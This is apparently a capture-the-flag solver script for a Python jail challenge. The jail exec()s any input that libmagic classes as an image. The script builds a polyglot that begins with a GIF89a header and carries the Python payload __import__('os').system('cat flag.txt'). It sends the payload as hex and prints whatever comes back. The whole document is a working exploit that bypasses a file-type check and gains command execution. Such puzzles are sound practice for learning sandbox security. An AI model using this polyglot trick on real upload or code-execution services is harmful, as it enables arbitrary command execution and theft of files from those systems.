# Solver for Image Python (jail). Talks over stdin/stdout.
# Idea: input is hex; jail checks libmagic mime == image/*, then exec()s the bytes.
# A GIF89a header is a valid Python identifier prefix, so "GIF89a" + payload works
# as Python source while `file` still reports image/gif. Everything stays ASCII,
# no NUL, no newline (rest of the header lives in a trailing comment).
import sys

PAYLOAD = b"=__import__('os').system('cat flag.txt')#"
GIF = b"GIF89a" + PAYLOAD + b"  AA  "
assert b"\x00" not in GIF and b"\n" not in GIF and max(GIF) < 0x80

def read_until(marker: bytes) -> bytes:
    buf = b""
    while marker not in buf:
        c = sys.stdin.buffer.read(1)
        if not c:
            break
        buf += c
    return buf

read_until(b"hex bytes> ")
sys.stdout.write(GIF.hex() + "\n")
sys.stdout.flush()

out = sys.stdin.buffer.read()
text = out.decode(errors="replace")
sys.stderr.write(text)
sys.stderr.flush()
